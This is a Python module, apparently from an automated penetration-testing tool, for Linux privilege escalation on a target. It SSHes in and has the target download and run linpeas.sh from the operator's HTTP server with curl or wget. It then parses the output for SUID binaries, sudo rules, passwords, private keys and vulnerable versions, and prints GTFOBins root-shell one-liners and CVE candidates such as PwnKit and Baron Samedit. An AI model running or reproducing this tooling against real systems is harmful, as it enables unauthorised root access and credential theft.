from __future__ import annotations

import re
import subprocess
import time
from pathlib import Path

from . import state
from .logger import log
from .util import lhost, run

ANSI = re.compile(r"\x1b\[[0-9;]*m")
# match owner-SUID bit (4th char = 's' or 'S') in ls -l style lines
SUID = re.compile(r"^-..[sS]\S*\s+.*?(/\S+)\s*$", re.MULTILINE)
CAPS = re.compile(r"(/[^\s]+)\s*[=|].*?(cap_\w+[\w,+]*)", re.IGNORECASE)
SUDO = re.compile(r"\((?:ALL|root)[^)]*\)\s*(?:NOPASSWD:\s*)?(.*)")
CRON = re.compile(r"^\s*[\d*/,-]+\s+[\d*/,-]+\s+[\d*/,-]+\s+[\d*/,-]+\s+[\d*/,-]+\s+\S+\s+(.+)$", re.MULTILINE)
PASSWD_IN_FILE = re.compile(r"(?:password|passwd|pwd)\s*[:=]\s*['\"]?([^\s'\"]{4,})", re.IGNORECASE)
SSHKEY = re.compile(r"-----BEGIN (?:OPENSSH|RSA|EC|DSA) PRIVATE KEY-----")
WRITABLE_SYS = re.compile(r"(/etc/(?:passwd|shadow|crontab|sudoers)|/etc/cron\.\S+|\S+\.service)")
NFS_NOSQ = re.compile(r"no_root_squash", re.IGNORECASE)
KERNEL = re.compile(r"Linux version (\d+\.\d+\.\d+)")
SUDO_VER = re.compile(r"[Ss]udo version (\d+\.\d+\.\d+(?:p\d+)?)")

GTFO = {
    "bash": "bash -p",
    "sh": "sh -p",
    "dash": "dash -p",
    "find": "find . -exec /bin/sh -p \\; -quit",
    "vim": "vim -c ':!/bin/sh'",
    "vi": "vi -c ':!/bin/sh'",
    "less": "less /etc/passwd  then !/bin/sh",
    "more": "more /etc/passwd  then !/bin/sh",
    "nmap": "nmap --interactive  then !sh  (old) / TF=$(mktemp);echo 'os.execute(\"/bin/sh\")' > $TF;nmap --script=$TF",
    "python": "python -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
    "python3": "python3 -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'",
    "perl": "perl -e 'exec \"/bin/sh\";'",
    "awk": "awk 'BEGIN {system(\"/bin/sh\")}'",
    "env": "env /bin/sh -p",
    "nice": "nice /bin/sh -p",
    "cp": "cp /bin/sh /tmp/sh; chmod u+s /tmp/sh; /tmp/sh -p",
    "tar": "tar cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "docker": "docker run -v /:/mnt --rm -it alpine chroot /mnt sh",
    "pkexec": "check CVE-2021-4034 (PwnKit)",
    "sudo": "sudo -l / sudo exploit by version",
}

KERNEL_HINTS = [
    (r"^3\.(?:[0-9]|1[0-5])\.", "DirtyCow / overlayfs candidates (verify distro patches)"),
    (r"^4\.4\.", "DirtyCow / overlayfs candidates (verify distro patches)"),
    (r"^4\.", "searchsploit linux kernel 4.x privilege escalation (verify distro)"),
    (r"^5\.[0-9]\.", "searchsploit linux kernel 5.x local privesc (verify distro)"),
    (r"^5\.1[0-5]\.", "searchsploit linux kernel 5.1x local privesc (verify distro)"),
]


def serve(payload_dir: str = "payloads", port: int = 8888, bind_host: str = "127.0.0.1") -> subprocess.Popen:
    if bind_host in {"0.0.0.0", "::"}:
        raise ValueError("payload server must not bind to all network interfaces")
    d = Path(payload_dir)
    d.mkdir(parents=True, exist_ok=True)
    proc = subprocess.Popen(
        ["python3", "-m", "http.server", str(port), "--bind", bind_host],
        cwd=str(d),
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    time.sleep(0.5)
    log.info("payload server: http://%s:%d (serving %s)", bind_host, port, d.resolve())
    return proc


def deliver_and_run(ip: str, user: str, password: str | None = None, key: str | None = None,
                    payload: str = "linpeas.sh", port: int = 8888, ssh_port: int = 22) -> str:
    """SSH into target, download+run linpeas from local HTTP server, return output."""
    url = f"http://{lhost(ip)}:{port}/{payload}"
    remote = (
        f"cd /tmp && "
        f"(curl -fsSL {url} -o lp.sh || wget -q {url} -O lp.sh) && "
        f"chmod +x lp.sh && ./lp.sh -a 2>/dev/null; "
        f"rm -f lp.sh"
    )

    base_ssh = f"ssh -o StrictHostKeyChecking=accept-new -o ConnectTimeout=15 -p {ssh_port} {user}@{ip}"
    env = None
    if key:
        cmd = f"{base_ssh} -i {Path(key).expanduser()} -o IdentitiesOnly=yes {shlex_quote(remote)}"
    elif password is not None:
        # use SSHPASS env to avoid exposing password in argv
        cmd = f"sshpass -e {base_ssh} {shlex_quote(remote)}"
        env = {"SSHPASS": password}
    else:
        log.error("privesc needs password or key")
        return ""

    text = run(cmd, "linpeas", timeout=1800, ip=ip, port=ssh_port, kind="privesc", env=env)
    state.add_cred(ip, ssh_port, "ssh", user, source="user-supplied")
    return text


def shlex_quote(s: str) -> str:
    # minimal safe quote for remote command passed as single ssh arg
    return "'" + s.replace("'", "'\"'\"'") + "'"


def parse(text: str) -> dict:
    t = ANSI.sub("", text or "")
    hits: dict = {
        "suid": sorted(set(SUID.findall(t))),
        "caps": [f"{p} ({c})" for p, c in CAPS.findall(t)],
        "sudo": [],
        "cron": sorted(set(CRON.findall(t)))[:30],
        "passwords": [],
        "keys": bool(SSHKEY.search(t)),
        "writable": sorted(set(WRITABLE_SYS.findall(t))),
        "nfs": bool(NFS_NOSQ.search(t)),
        "kernel": None,
        "sudo_ver": None,
        "exploits": [],
    }

    # sudo lines
    for line in t.splitlines():
        m = SUDO.search(line)
        if m and ("NOPASSWD" in line or "ALL" in line):
            hits["sudo"].append(line.strip()[:200])
    hits["sudo"] = list(dict.fromkeys(hits["sudo"]))[:20]

    # passwords (keep short unique-ish lines)
    seen = set()
    for m in PASSWD_IN_FILE.finditer(t):
        val = m.group(0).strip()[:120]
        low = val.lower()
        if any(x in low for x in ("password authentication", "password:", "#", "example", "placeholder")):
            continue
        if val not in seen:
            seen.add(val)
            hits["passwords"].append(val)
        if len(hits["passwords"]) >= 25:
            break

    km = KERNEL.search(t)
    hits["kernel"] = km.group(1) if km else None
    sm = SUDO_VER.search(t)
    hits["sudo_ver"] = sm.group(1) if sm else None

    # exploit hints
    if hits["kernel"]:
        for pat, note in KERNEL_HINTS:
            if re.match(pat, hits["kernel"]):
                hits["exploits"].append(f"{note} (kernel {hits['kernel']})")
                break
    if hits["sudo_ver"] and _lt(hits["sudo_ver"], "1.9.5p2"):
        hits["exploits"].append(f"CVE-2021-3156 Baron Samedit candidate (sudo {hits['sudo_ver']})")
    if any("pkexec" in x for x in hits["suid"]):
        hits["exploits"].append("CVE-2021-4034 PwnKit candidate (SUID pkexec)")
    if hits["nfs"]:
        hits["exploits"].append("no_root_squash export found - NFS privesc candidate")
    for b in hits["suid"]:
        name = b.rsplit("/", 1)[-1]
        if name in GTFO:
            hits["exploits"].append(f"GTFOBins: {b} -> {GTFO[name]}")
    for line in hits["sudo"]:
        for name, hint in GTFO.items():
            if f"/{name}" in line or line.endswith(name):
                hits["exploits"].append(f"sudo GTFOBins candidate: {name} -> {hint}")
    # dedupe
    hits["exploits"] = list(dict.fromkeys(hits["exploits"]))
    return hits


def _lt(a: str, b: str) -> bool:
    def parts(v: str) -> list[int]:
        out = []
        for x in re.split(r"[.p-]", v):
            if x.isdigit():
                out.append(int(x))
        return out
    pa, pb = parts(a), parts(b)
    n = max(len(pa), len(pb))
    pa += [0] * (n - len(pa))
    pb += [0] * (n - len(pb))
    return pa < pb


def report(hits: dict) -> None:
    print("\n=== PRIVESC HINTS ===")
    for label, key in [
        ("SUID", "suid"),
        ("CAPABILITIES", "caps"),
        ("SUDO", "sudo"),
        ("WRITABLE SYSTEM PATHS", "writable"),
        ("CRON", "cron"),
    ]:
        vals = hits.get(key) or []
        if vals:
            print(f"  {label}:")
            for v in vals[:15]:
                print(f"    - {v}")
    if hits.get("keys"):
        print("  SSH PRIVATE KEY material detected in output")
    if hits.get("passwords"):
        print("  Credential-ish lines:")
        for v in hits["passwords"][:10]:
            print(f"    - {v}")
    if hits.get("kernel"):
        print(f"  Kernel: {hits['kernel']}")
    if hits.get("sudo_ver"):
        print(f"  Sudo:   {hits['sudo_ver']}")
    exploits = hits.get("exploits") or []
    if exploits:
        print("  >>> EXPLOIT/PRIVESC CANDIDATES:")
        for e in exploits:
            print(f"    * {e}")
    else:
        print("  No automatic exploit match. Review cron/services/backups/configs manually.")
